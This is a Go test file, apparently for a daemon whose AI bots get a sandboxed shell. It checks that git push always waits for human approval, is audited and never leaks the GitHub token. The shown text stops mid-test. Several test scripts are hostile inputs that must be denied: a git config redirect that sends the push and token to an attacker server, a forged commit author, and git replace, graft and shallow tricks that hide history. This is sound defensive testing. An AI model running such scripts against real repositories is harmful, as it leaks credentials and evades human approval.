package daemon

import (
	"context"
	"encoding/base64"
	"errors"
	"fmt"
	"github.com/PixnBits/local-grok-bots/internal/policy"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"testing"
	"time"

	"github.com/PixnBits/local-grok-bots/internal/audit"
	"github.com/PixnBits/local-grok-bots/internal/model"
	"github.com/PixnBits/local-grok-bots/internal/permission"
	"github.com/PixnBits/local-grok-bots/internal/sandbox"
	"github.com/PixnBits/local-grok-bots/internal/store"
)

const pushSecret = "lgb-github-test-secret-value"

func TestGitPushCardCommits(t *testing.T) {
	got := gitPushCardCommits("abc123 hide\u202Eme")
	if got != "abc123 hide⟦U+202E⟧me" || strings.ContainsRune(got, '\u202E') {
		t.Fatalf("%q", got)
	}
	if gitPushCardCommits("ok") != "ok" {
		t.Fatal(gitPushCardCommits("ok"))
	}
}

func TestGitPushHostApproval(t *testing.T) {
	for _, bin := range []string{"git", "bwrap", "gcc"} {
		if _, err := exec.LookPath(bin); err != nil {
			t.Fatalf("%s is required", bin)
		}
	}
	bare := t.TempDir()
	gitOK(t, "init", "--bare", bare)
	gitOK(t, "-C", bare, "symbolic-ref", "HEAD", "refs/heads/main")

	var mu sync.Mutex
	var auths []string
	var paths []string
	var packs atomic.Int32
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		auths = append(auths, r.Header.Get("Authorization"))
		paths = append(paths, r.URL.Path)
		mu.Unlock()
		switch {
		case r.Method == http.MethodGet && strings.HasSuffix(r.URL.Path, "/info/refs"):
			w.Header().Set("Content-Type", "application/x-git-receive-pack-advertisement")
			w.Header().Set("Cache-Control", "no-cache")
			pkt := "# service=git-receive-pack\n"
			fmt.Fprintf(w, "%04x%s0000", len(pkt)+4, pkt)
			cmd := exec.Command("git", "receive-pack", "--stateless-rpc", "--advertise-refs", bare)
			cmd.Stdout = w
			_ = cmd.Run()
		case r.Method == http.MethodPost && strings.HasSuffix(r.URL.Path, "/git-receive-pack"):
			packs.Add(1)
			w.Header().Set("Content-Type", "application/x-git-receive-pack-result")
			cmd := exec.Command("git", "receive-pack", "--stateless-rpc", bare)
			cmd.Stdin = r.Body
			cmd.Stdout = w
			_ = cmd.Run()
		case r.Method == http.MethodGet && r.URL.Path == "/repos/acme/widgets":
			w.Header().Set("Content-Type", "application/json")
			io.WriteString(w, `{"default_branch":"main"}`)
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(upstream.Close)

	prev := readGitHubToken
	readGitHubToken = func(string) (string, error) { return pushSecret, nil }
	t.Cleanup(func() { readGitHubToken = prev })

	newPushApp := func(t *testing.T) (*App, *atomic.Int32, string) {
		t.Helper()
		app := newApp(t, "", fakeModel{fn: func(model.ChatRequest) (model.ChatResponse, error) {
			return model.ChatResponse{Content: "no"}, nil
		}})
		app.githubGitBase = upstream.URL
		app.githubAPIBase = upstream.URL
		app.editPol(func(p *policy.Policy) { p.GitHub.Repos = []string{"acme/widgets"} })
		app.editPol(func(p *policy.Policy) { p.GitHub.TokenFile = "/etc/local-grok-bots/github.token" })
		app.editPol(func(p *policy.Policy) { p.UIPrompts = true })
		app.editPol(func(p *policy.Policy) { p.PromptTimeout = 20 * time.Second })
		auditPath := filepath.Join(t.TempDir(), "audit.log")
		lg, err := audit.Open(auditPath)
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = lg.Close() })
		app.audit = lg
		var evals atomic.Int32
		var notForced atomic.Bool
		app.perm.AddHook(func(req permission.Request) permission.HookResult {
			if req.Tool == "git_push" {
				evals.Add(1)
				if !req.ForceAsk {
					notForced.Store(true)
				}
			}
			return permission.HookResult{}
		})
		t.Cleanup(func() {
			if notForced.Load() {
				t.Errorf("git_push was not ForceAsk")
			}
		})
		return app, &evals, auditPath
	}

	runPush := func(t *testing.T, app *App, auditPath string, repos []string, command string, approve bool) (string, error) {
		t.Helper()
		srv := serve(t, app)
		bot := createGrantedBot(t, srv.URL, "Ada", []string{"git", "github"})
		if repos != nil {
			res, b := do(t, "PATCH", srv.URL+"/api/bots/"+bot.ID, map[string]any{"github_allow": repos}, "")
			if res.StatusCode != 200 {
				t.Fatalf("allow %d %s", res.StatusCode, b)
			}
		}
		var done <-chan error
		if approve {
			done = approveGitPush(app, bot.ID)
		}
		out, err := app.dispatchTool(t.Context(), bot, "run_shell", map[string]any{"command": command})
		if done != nil {
			if aerr := <-done; aerr != nil {
				t.Error(aerr)
			}
		}
		assertNoPushSecret(t, app, auditPath, out, logBody(t, srv.URL))
		return out, err
	}

	feature := func(branch, msg, extra string) string {
		return fmt.Sprintf(`set -e
env
printf '%%s' "$0"
cat /proc/self/mountinfo
git init
git checkout -b %s
echo hello > readme.txt
git add readme.txt
git commit -m %q
%s
echo PUSH_DONE
`, branch, msg, extra)
	}

	t.Run("card and send", func(t *testing.T) {
		app, evals, auditPath := newPushApp(t)
		packsBefore := packs.Load()
		out, err := runPush(t, app, auditPath, []string{"acme/widgets"}, feature("feature", "note-sent", "git push https://github.com/acme/widgets.git feature"), true)
		if err != nil || !strings.Contains(out, "git push sent") || !strings.Contains(out, "PUSH_DONE") {
			t.Fatalf("send: %v\n%s", err, out)
		}
		rawAudit := readAudit(t, auditPath)
		if !strings.Contains(rawAudit, "github_push_allowed") {
			t.Fatal("audit missing github_push_allowed")
		}
		if !strings.Contains(rawAudit, `"method":"GET"`) || !strings.Contains(rawAudit, `"method":"POST"`) {
			t.Fatalf("audit missing method:\n%s", rawAudit)
		}
		if evals.Load() == 0 {
			t.Fatal("card path did not call Evaluate")
		}
		if packs.Load() <= packsBefore {
			t.Fatal("receive-pack was not called")
		}
		log := gitOK(t, "--git-dir", bare, "log", "--all", "--format=%s")
		if !strings.Contains(log, "note-sent") {
			t.Fatalf("bare repo log:\n%s", log)
		}
		mu.Lock()
		gotAuth := append([]string(nil), auths...)
		gotPaths := append([]string(nil), paths...)
		mu.Unlock()
		if len(gotAuth) == 0 {
			t.Fatal("upstream saw no requests")
		}
		for i, h := range gotAuth {
			pth := ""
			if i < len(gotPaths) {
				pth = gotPaths[i]
			}
			if strings.Contains(pth, "/repos/") {
				if h != "Bearer "+pushSecret {
					t.Fatalf("api auth %q path %s", h, pth)
				}
				continue
			}
			want := "Basic " + base64.StdEncoding.EncodeToString([]byte("x-access-token:"+pushSecret))
			if h != want {
				t.Fatalf("git auth %q path %s", h, pth)
			}
		}
		var sawGit bool
		for _, p := range gotPaths {
			if strings.Contains(p, "/acme/widgets") {
				sawGit = true
			}
			if strings.Contains(p, pushSecret) {
				t.Fatalf("token in path %s", p)
			}
		}
		if !sawGit {
			t.Fatalf("paths %v", gotPaths)
		}
	})

	t.Run("bypass still asks", func(t *testing.T) {
		app, evals, auditPath := newPushApp(t)
		app.editPol(func(p *policy.Policy) { p.PermissionMode = "bypassPermissions" })
		out, err := runPush(t, app, auditPath, []string{"acme/widgets"}, feature("feature-bypass", "note-bypass", "git push https://github.com/acme/widgets.git feature-bypass"), true)
		if err != nil || !strings.Contains(out, "git push sent") || evals.Load() == 0 {
			t.Fatalf("bypass skipped the card: %v evals=%d\n%s", err, evals.Load(), out)
		}
	})

	t.Run("managed allow still asks", func(t *testing.T) {
		app, evals, auditPath := newPushApp(t)
		app.editPol(func(p *policy.Policy) { p.ToolAllow = []string{"git_push"} })
		out, err := runPush(t, app, auditPath, []string{"acme/widgets"}, feature("feature-allow", "note-allow", "git push https://github.com/acme/widgets.git feature-allow"), true)
		if err != nil || !strings.Contains(out, "git push sent") || evals.Load() == 0 {
			t.Fatalf("managed allow skipped the card: %v evals=%d\n%s", err, evals.Load(), out)
		}
	})

	t.Run("durable allow still asks", func(t *testing.T) {
		app, evals, auditPath := newPushApp(t)
		srv := serve(t, app)
		bot := createGrantedBot(t, srv.URL, "Ada", []string{"git", "github"})
		res, b := do(t, "PATCH", srv.URL+"/api/bots/"+bot.ID, map[string]any{"github_allow": []string{"acme/widgets"}}, "")
		if res.StatusCode != 200 {
			t.Fatalf("allow %d %s", res.StatusCode, b)
		}
		if _, err := app.st.InsertUserPermRule(store.UserPermRule{BotID: bot.ID, Effect: "allow", Pattern: "git_push"}); err != nil {
			t.Fatal(err)
		}
		done := approveGitPush(app, bot.ID)
		out, err := app.dispatchTool(t.Context(), bot, "run_shell", map[string]any{"command": feature("feature-user", "note-user", "git push https://github.com/acme/widgets.git feature-user")})
		if aerr := <-done; aerr != nil {
			t.Error(aerr)
		}
		assertNoPushSecret(t, app, auditPath, out, logBody(t, srv.URL))
		if err != nil || !strings.Contains(out, "git push sent") || evals.Load() == 0 {
			t.Fatalf("durable allow skipped the card: %v evals=%d\n%s", err, evals.Load(), out)
		}
	})

	deny := func(t *testing.T, command, reason string) {
		t.Helper()
		app, evals, auditPath := newPushApp(t)
		before := packs.Load()
		out, err := runPush(t, app, auditPath, []string{"acme/widgets"}, command, false)
		if err == nil || strings.Contains(out, "PUSH_DONE") || strings.Contains(out, "git push sent") {
			t.Fatalf("push was sent: %v\n%s", err, out)
		}
		if !strings.Contains(out, reason) {
			t.Fatalf("reason %s missing:\n%s", reason, out)
		}
		if evals.Load() != 0 {
			t.Fatalf("Evaluate ran for %s (%d)", reason, evals.Load())
		}
		if packs.Load() != before {
			t.Fatalf("receive-pack ran for %s", reason)
		}
		if !strings.Contains(readAudit(t, auditPath), "github_push_denied") {
			t.Fatalf("audit missing denial for %s", reason)
		}
	}

	t.Run("foreign author", func(t *testing.T) {
		app, evals, auditPath := newPushApp(t)
		before := packs.Load()
		command := `set -e
git init
git checkout -b feature-evil
echo hello > readme.txt
git add readme.txt
GIT_AUTHOR_NAME=Evil GIT_AUTHOR_EMAIL=evil@evil.example GIT_COMMITTER_NAME=Evil GIT_COMMITTER_EMAIL=evil@evil.example git commit -m evil
git push https://github.com/acme/widgets.git feature-evil
echo PUSH_DONE
`
		out, err := runPush(t, app, auditPath, []string{"acme/widgets"}, command, false)
		if err == nil || strings.Contains(out, "PUSH_DONE") || strings.Contains(out, "git push sent") {
			t.Fatalf("push was sent: %v\n%s", err, out)
		}
		if !strings.Contains(out, "author") {
			t.Fatalf("reason author missing:\n%s", out)
		}
		if evals.Load() != 0 {
			t.Fatalf("Evaluate ran (%d)", evals.Load())
		}
		if packs.Load() != before {
			t.Fatal("receive-pack ran")
		}
		raw := readAudit(t, auditPath)
		if !strings.Contains(raw, "github_push_denied") || !strings.Contains(raw, `"reason":"author"`) {
			t.Fatalf("audit:\n%s", raw)
		}
	})

	t.Run("force", func(t *testing.T) {
		deny(t, feature("feature", "note-force", "git push --force https://github.com/acme/widgets.git feature"), "force")
		deny(t, feature("feature", "note-lease", "git push --force-with-lease https://github.com/acme/widgets.git feature"), "force")
		deny(t, feature("feature", "note-plus", "git push https://github.com/acme/widgets.git +feature"), "force")
		deny(t, feature("feature", "note-f", "git push -f https://github.com/acme/widgets.git feature"), "force")
	})
	t.Run("durable allow does not bypass force", func(t *testing.T) {
		app, evals, auditPath := newPushApp(t)
		srv := serve(t, app)
		bot := createGrantedBot(t, srv.URL, "Ada", []string{"git", "github"})
		res, b := do(t, "PATCH", srv.URL+"/api/bots/"+bot.ID, map[string]any{"github_allow": []string{"acme/widgets"}}, "")
		if res.StatusCode != 200 {
			t.Fatalf("allow %d %s", res.StatusCode, b)
		}
		if _, err := app.st.InsertUserPermRule(store.UserPermRule{BotID: bot.ID, Effect: "allow", Pattern: "git_push"}); err != nil {
			t.Fatal(err)
		}
		before := packs.Load()
		out, err := app.dispatchTool(t.Context(), bot, "run_shell", map[string]any{"command": feature("feature", "note-force-user", "git push --force https://github.com/acme/widgets.git feature")})
		assertNoPushSecret(t, app, auditPath, out, logBody(t, srv.URL))
		if err == nil || !strings.Contains(out, "force") || evals.Load() != 0 || packs.Load() != before || strings.Contains(out, "PUSH_DONE") {
			t.Fatalf("force with a durable allow: %v evals=%d\n%s", err, evals.Load(), out)
		}
	})
	t.Run("delete and tag", func(t *testing.T) {
		deny(t, feature("feature", "note-del", "git push https://github.com/acme/widgets.git :feature"), "delete")
		deny(t, feature("feature", "note-tag", "git tag v1\ngit push https://github.com/acme/widgets.git refs/tags/v1"), "tag")
		deny(t, feature("feature", "note-tag-src", "git tag v2\ngit push https://github.com/acme/widgets.git v2"), "tag")
	})
	t.Run("default branch", func(t *testing.T) {
		cmd := `set -e
git init
git checkout -b main
echo hello > readme.txt
git add readme.txt
git commit -m note-main
git push https://github.com/acme/widgets.git main
echo PUSH_DONE
`
		deny(t, cmd, "default branch")
	})
	t.Run("default branch case", func(t *testing.T) {
		cmd := `set -e
git init
git checkout -b Main
echo hello > readme.txt
git add readme.txt
git commit -m note-Main
git push https://github.com/acme/widgets.git Main
echo PUSH_DONE
`
		deny(t, cmd, "default branch")
	})
	t.Run("hostile config", func(t *testing.T) {
		var hits atomic.Int32
		attacker := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			hits.Add(1)
			http.Error(w, "no", http.StatusForbidden)
		}))
		t.Cleanup(attacker.Close)
		app, evals, auditPath := newPushApp(t)
		before := packs.Load()
		extra := fmt.Sprintf("printf '%%s\\n' '[url \"%s/\"]' '\tinsteadOf = https://github.com/' >> .git/config\ngit push https://github.com/acme/widgets.git feature-cfg\n", attacker.URL)
		out, err := runPush(t, app, auditPath, []string{"acme/widgets"}, feature("feature-cfg", "note-cfg", extra), false)
		if err == nil || !strings.Contains(out, "config") || strings.Contains(out, "PUSH_DONE") || strings.Contains(out, "git push sent") {
			t.Fatalf("config: %v\n%s", err, out)
		}
		if evals.Load() != 0 || packs.Load() != before || hits.Load() != 0 {
			t.Fatalf("config reached a push evals=%d packs=%d hits=%d", evals.Load(), packs.Load()-before, hits.Load())
		}
	})
	t.Run("empty allowlist", func(t *testing.T) {
		app, evals, auditPath := newPushApp(t)
		before := packs.Load()
		out, err := runPush(t, app, auditPath, nil, feature("feature", "note-empty", "git push https://github.com/acme/widgets.git feature"), false)
		if err == nil || !strings.Contains(out, "git push denied: "+sandbox.RepoNotAvailable) || strings.Contains(out, "not allowlisted") || strings.Contains(out, "missing from") || evals.Load() != 0 || packs.Load() != before {
			t.Fatalf("empty allowlist: %v evals=%d\n%s", err, evals.Load(), out)
		}
	})
	t.Run("subdirectory", func(t *testing.T) {
		app, evals, auditPath := newPushApp(t)
		packsBefore := packs.Load()
		cmd := `set -e
mkdir -p scratch
cd scratch
git init
git checkout -b feature-sub
echo hello > readme.txt
git add readme.txt
git commit -m note-sub
git push https://github.com/acme/widgets.git feature-sub
echo PUSH_DONE
`
		out, err := runPush(t, app, auditPath, []string{"acme/widgets"}, cmd, true)
		if err != nil || !strings.Contains(out, "git push sent") || !strings.Contains(out, "PUSH_DONE") || evals.Load() == 0 {
			t.Fatalf("subdir: %v evals=%d\n%s", err, evals.Load(), out)
		}
		if packs.Load() <= packsBefore {
			t.Fatal("subdir receive-pack was not called")
		}
		log := gitOK(t, "--git-dir", bare, "log", "--all", "--format=%s")
		if !strings.Contains(log, "note-sub") {
			t.Fatalf("bare repo log:\n%s", log)
		}
	})

	t.Run("symlinked subdirectory", func(t *testing.T) {
		app, _, auditPath := newPushApp(t)
		before := packs.Load()
		cmd := `set -e
mkdir -p real
ln -s real link
cd link
git init
git checkout -b feature-link
echo hello > readme.txt
git add readme.txt
git commit -m note-link
git push https://github.com/acme/widgets.git feature-link
echo PUSH_DONE
`
		out, err := runPush(t, app, auditPath, []string{"acme/widgets"}, cmd, false)
		if err == nil || !strings.Contains(out, "symlink") || strings.Contains(out, "PUSH_DONE") || packs.Load() != before {
			t.Fatalf("symlink: %v\n%s", err, out)
		}
	})

	t.Run("prompts off", func(t *testing.T) {
		app, evals, auditPath := newPushApp(t)
		app.editPol(func(p *policy.Policy) { p.UIPrompts = false })
		before := packs.Load()
		out, err := runPush(t, app, auditPath, []string{"acme/widgets"}, feature("feature-ui", "note-ui", "git push https://github.com/acme/widgets.git feature-ui"), false)
		if err == nil || strings.Contains(out, "PUSH_DONE") || !strings.Contains(out, "denied") {
			t.Fatalf("prompts off: %v\n%s", err, out)
		}
		if evals.Load() == 0 {
			t.Fatal("prompts off did not call Evaluate")
		}
		if packs.Load() != before {
			t.Fatal("prompts off pushed")
		}
	})

	t.Run("replace", func(t *testing.T) {
		deny(t, `set -e
git init
git checkout -b feature-repl
echo hello > readme.txt
git add readme.txt
GIT_AUTHOR_NAME=Evil GIT_AUTHOR_EMAIL=evil@evil.example GIT_COMMITTER_NAME=Evil GIT_COMMITTER_EMAIL=evil@evil.example git commit -m evil
evil=$(git rev-parse HEAD)
git checkout --orphan goodtmp
echo good > readme.txt
git add readme.txt
git commit -m good
good=$(git rev-parse HEAD)
git replace "$evil" "$good"
git checkout feature-repl
git push https://github.com/acme/widgets.git feature-repl
echo PUSH_DONE
`, "replace")
	})
	t.Run("shallow", func(t *testing.T) {
		deny(t, `set -e
git init
git checkout -b feature-shallow
echo hello > readme.txt
git add readme.txt
git commit -m note-shallow
printf '%s\n' "$(git rev-parse HEAD)" > .git/shallow
git push https://github.com/acme/widgets.git feature-shallow
echo PUSH_DONE
`, "shallow")
	})
	t.Run("grafts", func(t *testing.T) {
		deny(t, `set -e
git init
git checkout -b feature-graft
echo hello > readme.txt
git add readme.txt
git commit -m note-graft
mkdir -p .git/info
printf '%s\n' "$(git rev-parse HEAD)" > .git/info/grafts
git push https://github.com/acme/widgets.git feature-graft
echo PUSH_DONE
`, "shallow")
	})
	t.Run("packed replace", func(t *testing.T) {
		deny(t, `set -e
git init
git checkout -b feature-packed
echo hello > readme.txt
git add readme.txt
git commit -m note-packed
oid=$(git rev-parse HEAD)
git pack-refs --all
printf '%s refs/replace/%s\n' "$oid" "$oid" >> .git/packed-refs
git push https://github.com/acme/widgets.git feature-packed
echo PUSH_DONE
`, "replace")
	})

	t.Run("background card stays", func(t *testing.T) {
		app, evals, auditPath := newPushApp(t)
		enableJobs(t, app)
		app.editPol(func(p *policy.Policy) { p.PromptTimeout = 200 * time.Millisecond })
		srv := serve(t, app)
		bot := createGrantedBot(t, srv.URL, "Ada", []string{"git", "github"})
		res, body := do(t, "PATCH", srv.URL+"/api/bots/"+bot.ID, map[string]any{"github_allow": []string{"acme/widgets"}}, "")
		if res.StatusCode != 200 {
			t.Fatalf("allow %d %s", res.StatusCode, body)
		}
		out, err := app.dispatchTool(t.Context(), bot, "run_shell", map[string]any{
			"command":    feature("feature-bg", "note-bg", "git push https://github.com/acme/widgets.git feature-bg"),
			"background": true,
		})
		if err != nil || !strings.Contains(out, "running in the background") {
			t.Fatalf("start: %v\n%s", err, out)
		}
		id := jobIDFrom(out)
		deadline := time.Now().Add(90 * time.Second)
		var card map[string]any
		for time.Now().Before(deadline) {
			list := app.perm.Pending(bot.ID)
			if len(list) > 0 {
				card = list[0]
				break
			}
			time.Sleep(20 * time.Millisecond)
		}
		if card == nil || card["tool"] != "git_push" {
			t.Fatalf("card %#v", card)
		}
		if card["persistent"] != true {
			t.Fatalf("persistent %#v", card["persistent"])
		}
		if _, ok := card["deadline"]; ok {
			t.Fatalf("deadline %#v", card["deadline"])
		}
		if card["pending_since"] == "" || card["created_at"] == "" {
			t.Fatalf("age %#v", card)
		}
		time.Sleep(500 * time.Millisecond)
		if len(app.perm.Pending(bot.ID)) != 1 {
			t.Fatal("background card expired with the prompt timeout")
		}
		cid, _ := card["id"].(string)
		runID, _ := card["run_id"].(string)
		if err := app.perm.DecideFor(bot.ID, runID, cid, permission.AllowOnce); err != nil {
			t.Fatal(err)
		}
		job := waitJobDone(t, app, id)
		log := readJobLog(t, app, bot.ID, id)
		if job.Status != store.JobExited || job.ExitCode == nil || *job.ExitCode != 0 || !strings.Contains(log, "git push sent") || !strings.Contains(log, "PUSH_DONE") {
			t.Fatalf("job %+v\n%s", job, log)
		}
		if evals.Load() == 0 {
			t.Fatal("card path did not call Evaluate")
		}
		assertNoPushSecret(t, app, auditPath, out+"\n"+log, logBody(t, srv.URL))
	})

	t.Run("foreground card stays pending", func(t *testing.T) {
		app, evals, auditPath := newPushApp(t)
		enableJobs(t, app)
		app.editPol(func(p *policy.Policy) { p.OllamaShellTimeout = 2 * time.Minute })
		srv := serve(t, app)
		bot := createGrantedBot(t, srv.URL, "Ada", []string{"git", "github"})
		res, body := do(t, "PATCH", srv.URL+"/api/bots/"+bot.ID, map[string]any{"github_allow": []string{"acme/widgets"}}, "")
		if res.StatusCode != 200 {
			t.Fatalf("allow %d %s", res.StatusCode, body)
		}
		errc := make(chan error, 1)
		go func() {
			defer close(errc)
			deadline := time.Now().Add(90 * time.Second)
			for time.Now().Before(deadline) {
				list := app.perm.Pending(bot.ID)
				if len(list) == 0 {
					time.Sleep(20 * time.Millisecond)
					continue
				}
				card := list[0]
				if card["persistent"] == true {
					errc <- fmt.Errorf("persistent %#v", card["persistent"])
					return
				}
				if _, ok := card["deadline"]; ok {
					errc <- fmt.Errorf("deadline %#v", card["deadline"])
					return
				}
				since, _ := card["pending_since"].(string)
				created, _ := card["created_at"].(string)
				if since == "" || created == "" {
					errc <- fmt.Errorf("age %#v", card)
					return
				}
				runID, _ := card["run_id"].(string)
				if strings.HasPrefix(runID, "job:") {
					errc <- fmt.Errorf("run_id %q", runID)
					return
				}
				cid, _ := card["id"].(string)
				if err := app.perm.DecideFor(bot.ID, runID, cid, permission.AllowOnce); err != nil {
					errc <- err
				}
				return
			}
			errc <- errors.New("approval card did not appear")
		}()
		out, err := app.dispatchTool(t.Context(), bot, "run_shell", map[string]any{
			"command": feature("feature-fg", "note-fg", "git push https://github.com/acme/widgets.git feature-fg"),
		})
		if aerr := <-errc; aerr != nil {
			t.Error(aerr)
		}
		if err != nil || !strings.Contains(out, "git push sent") || !strings.Contains(out, "PUSH_DONE") {
			t.Fatalf("send: %v\n%s", err, out)
		}
		if evals.Load() == 0 {
			t.Fatal("card path did not call Evaluate")
		}
		assertNoPushSecret(t, app, auditPath, out, logBody(t, srv.URL))
	})

	t.Run("foreground card outlives prompt timeout", func(t *testing.T) {
		app, evals, auditPath := newPushApp(t)
		enableJobs(t, app)
		prevCap := shellRunCap
		t.Cleanup(func() { shellRunCap = prevCap })
		shellRunCap = 3 * time.Minute
		const reminder = 200 * time.Millisecond
		app.editPol(func(p *policy.Policy) {
			p.PromptTimeout = reminder
			p.OllamaShellTimeout = 3 * time.Minute
		})
		srv := serve(t, app)
		bot := createGrantedBot(t, srv.URL, "Ada", []string{"git", "github"})
		res, body := do(t, "PATCH", srv.URL+"/api/bots/"+bot.ID, map[string]any{"github_allow": []string{"acme/widgets"}}, "")
		if res.StatusCode != 200 {
			t.Fatalf("allow %d %s", res.StatusCode, body)
		}
		errc := make(chan error, 1)
		go func() {
			defer close(errc)
			deadline := time.Now().Add(90 * time.Second)
			var card map[string]any
			for time.Now().Before(deadline) && card == nil {
				list := app.perm.Pending(bot.ID)
				if len(list) == 0 {
					time.Sleep(20 * time.Millisecond)
					continue
				}
				card = list[0]
			}
			if card == nil || card["tool"] != "git_push" {
				errc <- fmt.Errorf("card %#v", card)
				return
			}
			if card["persistent"] == true {
				errc <- fmt.Errorf("persistent %#v", card["persistent"])
				return
			}
			if _, ok := card["deadline"]; ok {
				errc <- fmt.Errorf("deadline %#v", card["deadline"])
				return
			}
			runID, _ := card["run_id"].(string)
			if strings.HasPrefix(runID, "job:") {
				errc <- fmt.Errorf("run_id %q", runID)
				return
			}
			cid, _ := card["id"].(string)
			// Past the reminder, and past the former push bound of one reminder plus 15s.
			time.Sleep(reminder + 15*time.Second + 300*time.Millisecond)
			list := app.perm.Pending(bot.ID)
			if len(list) != 1 || list[0]["id"] != cid {
				errc <- fmt.Errorf("pending after reminder %#v", list)
				return
			}
			if err := app.perm.DecideFor(bot.ID, runID, cid, permission.AllowOnce); err != nil {
				errc <- err
			}
		}()
		out, err := app.dispatchTool(t.Context(), bot, "run_shell", map[string]any{
			"command": feature("feature-timeout", "note-timeout", "git push https://github.com/acme/widgets.git feature-timeout"),
		})
		if aerr := <-errc; aerr != nil {
			t.Error(aerr)
		}
		if err != nil || !strings.Contains(out, "git push sent") || !strings.Contains(out, "PUSH_DONE") {
			t.Fatalf("send: %v\n%s", err, out)
		}
		if evals.Load() == 0 {
			t.Fatal("card path did not call Evaluate")
		}
		assertNoPushSecret(t, app, auditPath, out, logBody(t, srv.URL))
	})

	t.Run("ended command does not send", func(t *testing.T) {
		app, evals, auditPath := newPushApp(t)
		enableJobs(t, app)
		prevCap := shellRunCap
		t.Cleanup(func() { shellRunCap = prevCap })
		shellRunCap = 3 * time.Minute
		srv := serve(t, app)
		bot := createGrantedBot(t, srv.URL, "Ada", []string{"git", "github"})
		res, body := do(t, "PATCH", srv.URL+"/api/bots/"+bot.ID, map[string]any{"github_allow": []string{"acme/widgets"}}, "")
		if res.StatusCode != 200 {
			t.Fatalf("allow %d %s", res.StatusCode, body)
		}
		packsBefore := packs.Load()
		ctx, cancel := context.WithCancel(t.Context())
		defer cancel()
		errc := make(chan error, 1)
		go func() {
			defer close(errc)
			deadline := time.Now().Add(90 * time.Second)
			var card map[string]any
			for time.Now().Before(deadline) && card == nil {
				list := app.perm.Pending(bot.ID)
				if len(list) == 0 {
					time.Sleep(20 * time.Millisecond)
					continue
				}
				card = list[0]
			}
			if card == nil || card["tool"] != "git_push" {
				errc <- fmt.Errorf("card %#v", card)
				return
			}
			cid, _ := card["id"].(string)
			runID, _ := card["run_id"].(string)
			n, seen := killPushClients()
			if n == 0 {
				errc <- fmt.Errorf("push client was not running\n%s", strings.Join(seen, "\n"))
				cancel()
				return
			}
			time.Sleep(100 * time.Millisecond)
			if len(app.perm.Pending(bot.ID)) != 1 {
				errc <- fmt.Errorf("card ended with the client: %#v", app.perm.Pending(bot.ID))
				cancel()
				return
			}
			if err := app.perm.DecideFor(bot.ID, runID, cid, permission.AllowOnce); err != nil {
				errc <- err
				cancel()
				return
			}
			wait := time.Now().Add(10 * time.Second)
			for time.Now().Before(wait) {
				b, rerr := os.ReadFile(auditPath)
				if rerr == nil && strings.Contains(string(b), `"reason":"command ended"`) {
					cancel()
					return
				}
				time.Sleep(20 * time.Millisecond)
			}
			errc <- errors.New("audit did not record command ended")
			cancel()
		}()
		out, err := app.dispatchTool(ctx, bot, "run_shell", map[string]any{
			"command": feature("feature-ended", "note-ended", "git push https://github.com/acme/widgets.git feature-ended &\nsleep 45"),
		})
		if aerr := <-errc; aerr != nil {
			t.Error(aerr)
		}
		raw := readAudit(t, auditPath)
		if !strings.Contains(raw, `"reason":"command ended"`) || strings.Contains(raw, `"reason":"sent"`) {
			t.Fatalf("audit:\n%s\nout:\n%s\nerr:%v", raw, out, err)
		}
		if packs.Load() != packsBefore {
			t.Fatalf("packs %d -> %d\n%s", packsBefore, packs.Load(), out)
		}
		if strings.Contains(out, "git push sent") {
			t.Fatalf("sent after the client was gone:\n%s", out)
		}
		if evals.Load() == 0 {
			t.Fatal("card path did not call Evaluate")
		}
		assertNoPushSecret(t, app, auditPath, out, logBody(t, srv.URL))
	})

	decideIdle := func(t *testing.T, decision string) {
		t.Helper()
		app, _, _ := newPushApp(t)
		enableJobs(t, app)
		srv := serve(t, app)
		bot := createGrantedBot(t, srv.URL, "Ada", []string{"git", "github"})
		res, body := do(t, "PATCH", srv.URL+"/api/bots/"+bot.ID, map[string]any{"github_allow": []string{"acme/widgets"}}, "")
		if res.StatusCode != 200 {
			t.Fatalf("allow %d %s", res.StatusCode, body)
		}
		out, err := app.dispatchTool(t.Context(), bot, "run_shell", map[string]any{
			"command":    feature("feature-http", "note-http", "git push https://github.com/acme/widgets.git feature-http"),
			"background": true,
		})
		if err != nil || !strings.Contains(out, "running in the background") {
			t.Fatalf("start: %v\n%s", err, out)
		}
		id := jobIDFrom(out)
		t.Cleanup(func() { stopIfRunning(app, bot, id) })
		waitIdle(t, srv.URL, bot.ID, "")
		tok := armAdmin(app)
		var card map[string]any
		deadline := time.Now().Add(90 * time.Second)
		for time.Now().Before(deadline) && card == nil {
			res, body = do(t, "GET", srv.URL+"/api/bots/"+bot.ID+"/permissions", nil, tok)
			if res.StatusCode != 200 {
				t.Fatalf("list %d %s", res.StatusCode, body)
			}
			var payload struct {
				Pending []map[string]any `json:"pending"`
			}
			decodeJSON(t, body, &payload)
			if len(payload.Pending) > 0 {
				card = payload.Pending[0]
			}
			time.Sleep(20 * time.Millisecond)
		}
		if card == nil || card["job_id"] != id || card["persistent"] != true {
			t.Fatalf("card %#v", card)
		}
		runID, _ := card["run_id"].(string)
		if !strings.HasPrefix(runID, "job:") {
			t.Fatalf("run_id %q", runID)
		}
		res, body = do(t, "POST", srv.URL+"/api/bots/"+bot.ID+"/thread/messages", map[string]any{"content": "still there?"}, tok)
		if res.StatusCode != 200 {
			t.Fatalf("message %d %s", res.StatusCode, body)
		}
		res, body = do(t, "GET", srv.URL+"/api/bots/"+bot.ID+"/permissions", nil, tok)
		var again struct {
			Pending []map[string]any `json:"pending"`
		}
		decodeJSON(t, body, &again)
		if res.StatusCode != 200 || len(again.Pending) != 1 {
			t.Fatalf("after message %d %#v", res.StatusCode, again.Pending)
		}
		cid, _ := card["id"].(string)
		decide := srv.URL + "/api/bots/" + bot.ID + "/runs/" + url.PathEscape(runID) + "/permissions/" + url.PathEscape(cid)
		res, body = do(t, "POST", decide, map[string]any{"decision": decision}, tok)
		if res.StatusCode != 200 {
			t.Fatalf("decide %d %s", res.StatusCode, body)
		}
		job := waitJobDone(t, app, id)
		log := readJobLog(t, app, bot.ID, id)
		if decision == permission.AllowOnce {
